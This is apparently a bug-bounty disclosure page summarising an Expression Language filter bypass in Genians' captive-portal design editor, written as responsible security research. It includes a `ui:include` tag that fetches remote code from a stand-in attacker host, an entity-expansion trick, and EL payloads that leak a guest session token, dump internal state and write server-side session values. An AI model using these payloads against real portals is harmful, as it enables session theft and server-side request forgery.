# CWP Design Editor — EL Sandbox Bypass — Genians

| | |
|---|---|
| **Vendor / Program** | Genians (bug bounty program, contact Yechan Jin) |
| **Date reported** | 14 Nov 2026 |
| **Status** | **Excluded from reward** — requires an admin account with CWP-design-template edit permission; admin privilege acquisition not demonstrated; underlying issue already identified internally with improvement in progress (policy Art. 7(3)) |
| **Severity** | High (as reported) |
| **CWE** | CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement — EL Injection), CWE-918 (SSRF), CWE-200 (Information Exposure), CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes), CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) |
| **CVSS 4.0** | `CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` (PR:H — requires a CWP-design-edit admin; the trial admin account is what registration gives) |
| **Bounty** | — |
| **Researcher** | s3ck1llr |
| **Target** | `bountytest01.demo.genians.co.kr` (Genians' official bounty-test instance), build `NAC-CLOUD-R-154713-5.0.92.1030` |
| **References** | Gmail `1a1d903d650d4019` (form receipt, 14 Nov 2026), `1a1e6a7abf0ea60f` (receipt acknowledgement, 17 Nov 2026), `1a211a55013e781a` (follow-up, 25 Nov 2026), `1a2155af9ccf8138` (excluded from reward, 26 Nov 2026) |

> **Full submission.** The complete report as submitted — with every
> payload, request and response — is in
> [`../../assets/genians/cwp/REPORT.md`](../../assets/genians/cwp/REPORT.md).
> This page is a summary; the REPORT.md is the authoritative record.

## Summary

Genians added a save-time Expression Language filter to the Captive Web
Portal (CWP) design editor after an earlier bypass (GN-32207). The filter
is bypassed **two ways**, and the bypass executes EL on the live,
unauthenticated guest page:

1. **`<ui:include src="http://attacker/doc.xhtml">`** — the editor stores
   the tag; the guest page fetches and compiles the remote document at
   render time, executing any EL inside it.
2. **XML entity expansion** — `<!ENTITY expr "#{9*9}">` is substituted
   *before* EL evaluation, so the filter never sees the expression.

Confirmed on the real guest page: `#{9*9}` renders `EL-ARITH=81`. From
there the bypass yields a live guest session token, a full internal class
dump, persistent server-side session writes, arbitrary response content,
and confirmed server-side request forgery.

## Technical details

### Bypass 1 — `<ui:include>` (render-time fetch + compile)

A `<ui:include>` tag pointing at an attacker-controlled `.xhtml` document
passes the save-time filter. When a guest loads the portal page, the
server fetches the remote document and compiles it — including any EL
expressions it contains. The filter runs at save time; the fetch and
compile happen at render time, after the filter is long gone.

### Bypass 2 — XML entity expansion

An XML entity such as `<!ENTITY expr "#{9*9}">` is expanded by the XML
parser before EL evaluation. The save-time filter inspects the raw template
and sees only the entity reference; the EL expression materialises
afterwards.

### Confirmed impacts (all on the live unauthenticated guest page)

1. **Live guest session token disclosure** — `#{session.id}`-style EL
   returns the guest's live `JSESSIONID`.
2. **Internal class dump** — `#{facesContext.attributes}` dumps the
   framework's internal state, including
   `com.sun.faces.facelets.tag.jsf.CompositeComponentTagHandler`,
   `com.genians.cwp2.gncomponent.LatestNotice` and similar classes.
3. **Persistent session write** —
   `#{sessionScope.put('PROOF_KEY','PROOF_VAL_0917')}` wrote a value that
   survived two subsequent payload-free requests and was read back via
   `#{sessionScope.get('PROOF_KEY')}`.
4. **Arbitrary response content** — EL output is rendered into the guest
   page.
5. **Confirmed SSRF** — the server called back to the researcher's
   interactsh listener from `43.203.67.118` with User-Agent
   `Java/17.0.20.1` (raw log:
   [`../../assets/genians/cwp/OOB_PROOF_interactsh.log`](../../assets/genians/cwp/OOB_PROOF_interactsh.log)).

### What was NOT achieved (tested and blocked)

- **IMDS probe** (`169.254.169.254`) hung for 3+ minutes — reported as
  **unverified**; no credential material was retrieved.
- `getClass()` chains, `ImportHandler` / static access, and XXE-to-file-read
  were all blocked. **No RCE and no local file read.**

### Cleanup

The template was restored byte-for-byte to its baseline (706 bytes) after
testing, and the cleanup was verified
(`proof_08_final_clean.png`, `final_clean_round2.jpg`).

## Impact

A CWP-design admin can turn the captive portal — the page every
unauthenticated guest sees — into an EL execution surface: session tokens
leak, server-side state is dumped and written, arbitrary content is
injected into the guest page, and the server can be made to issue requests
to internal or external hosts. The vendor's position is that the
prerequisite (a CWP-design-edit admin account) and the internal status of
the underlying issue keep it out of reward scope; the bypass itself is real
and demonstrated end-to-end.

## Remediation / fix status

Excluded from reward (26 Nov 2026). The underlying issue was already
identified internally with an improvement in progress.

## Proof of concept

Screenshots are **redacted** — the originals exposed a live guest
`JSESSIONID` and the demo node IP. Black boxes cover the token values and
the node IP; everything else (EL proof output, class dump, editor state,
build number) is unchanged. Unredacted originals are kept offline.

- Editor with the injected template: [`../../assets/genians/cwp/screenshots/proof_02a_editor_injected.png`](../../assets/genians/cwp/screenshots/proof_02a_editor_injected.png)
- Saved payload in the editor: [`../../assets/genians/cwp/screenshots/admin_template_saved_payload.jpg`](../../assets/genians/cwp/screenshots/admin_template_saved_payload.jpg)
- Live guest page, `EL-ARITH=81`: [`../../assets/genians/cwp/screenshots/guest_page_el_bypass_live.jpg`](../../assets/genians/cwp/screenshots/guest_page_el_bypass_live.jpg) · [view-source](../../assets/genians/cwp/screenshots/guest_page_view_source_live.jpg)
- Session token disclosure (redacted): [`../../assets/genians/cwp/screenshots/session_token_browser_load1.jpg`](../../assets/genians/cwp/screenshots/session_token_browser_load1.jpg) · [view-source](../../assets/genians/cwp/screenshots/session_token_viewsource_load2.jpg)
- Class dump: [`../../assets/genians/cwp/screenshots/attrs_dump_browser.jpg`](../../assets/genians/cwp/screenshots/attrs_dump_browser.jpg) · [view-source](../../assets/genians/cwp/screenshots/attrs_dump_viewsource.jpg)
- Persistent session write: [`../../assets/genians/cwp/screenshots/write_step_browser.jpg`](../../assets/genians/cwp/screenshots/write_step_browser.jpg) · [view-source](../../assets/genians/cwp/screenshots/write_step_viewsource.jpg)
- Read-back of the written value: [`../../assets/genians/cwp/screenshots/readback_step_browser.jpg`](../../assets/genians/cwp/screenshots/readback_step_browser.jpg) · [view-source](../../assets/genians/cwp/screenshots/readback_step_viewsource.jpg)
- Intermediate clean check: [`../../assets/genians/cwp/screenshots/intermediate_clean_check.jpg`](../../assets/genians/cwp/screenshots/intermediate_clean_check.jpg)
- Final clean state: [`../../assets/genians/cwp/screenshots/proof_08_final_clean.png`](../../assets/genians/cwp/screenshots/proof_08_final_clean.png) · [`../../assets/genians/cwp/screenshots/final_clean_round2.jpg`](../../assets/genians/cwp/screenshots/final_clean_round2.jpg)
- Build number: [`../../assets/genians/cwp/screenshots/proof_09_build_number.png`](../../assets/genians/cwp/screenshots/proof_09_build_number.png)
- SSRF callback log: [`../../assets/genians/cwp/OOB_PROOF_interactsh.log`](../../assets/genians/cwp/OOB_PROOF_interactsh.log)

## Disclosure timeline

| Date | Event |
|---|---|
| 14 Nov 2026 | Report submitted via the Genians form |
| 17 Nov 2026 | Receipt acknowledged |
| 25 Nov 2026 | Follow-up sent |
| 26 Nov 2026 | Excluded from reward (admin-gated; known internally; policy Art. 7(3)) |
